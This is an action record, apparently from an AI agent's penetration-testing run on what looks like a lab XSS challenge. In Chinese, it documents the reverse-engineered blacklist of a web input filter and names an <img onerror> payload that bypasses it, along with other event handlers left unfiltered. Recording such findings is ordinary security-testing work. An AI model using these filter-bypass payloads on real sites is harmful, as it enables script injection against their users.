# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 过滤规则全部探明，落档证据

## Params

```json
{"@action":"output_evidence","evidence":"## 过滤规则逆向结果 (Task 1-3)\n\n### 黑名单（触发拦截，响应显示 \"Sorry you can't use: 'X'\"）\n| 被过滤项 | 类型 | 触发响应特征 |\n|---|---|---|\n| `script` | 关键字 | 大小写不敏感，匹配子串（javascript:也触发） |\n| `onload` | 关键字 | 精确匹配 |\n| `'` | 单引号字符 | 精确匹配 |\n| `/` | 正斜杠字符 | 精确匹配 |\n\n### 未过滤（原样回显）\n| 字符/标签 | 回显情况 |\n|---|---|\n| `\u003c` | 原样输出 |\n| `\u003e` | 原样输出（单独使用时触发500，为模板解析问题非过滤） |\n| `\"` | 原样输出 |\n| 空格 | 原样输出 |\n| `\u003cimg src=x onerror=1\u003e` | 完整回显，未剥离 |\n| `\u003cimg src=x onerror=alert(\"XSS\")\u003e` | 完整回显，未过滤 |\n| `\u003cimg src=x onerror=alert(\u0026#39;XSS\u0026#39;)\u003e` | 完整回显，HTML实体未被解码前不触发'过滤 |\n\n### 导致500错误的输入（非过滤，为服务端模板崩溃）\n- 单独 `\u003e`\n- 单独 `()`\n\n### 关键结论\n- **可用绕过路径**：`\u003cimg src=x onerror=alert(\"XSS\")\u003e` 通过全部过滤规则且完整回显\n- `onerror` 不在黑名单，`\"` 不在黑名单，`alert` 不在黑名单\n- 单引号被过滤但双引号可用；`/` 被过滤但不影响此payload\n- `script`、`onload` 被过滤，但 `onerror`/`onmouseover`/`onfocus` 等事件未测试且不在已知黑名单","human_readable_thought":"过滤规则全部探明，落档证据","identifier":"filter_rules_evidence","next_movements":[{"id":"filter_rule_enumeration","op":"done"}]}
```

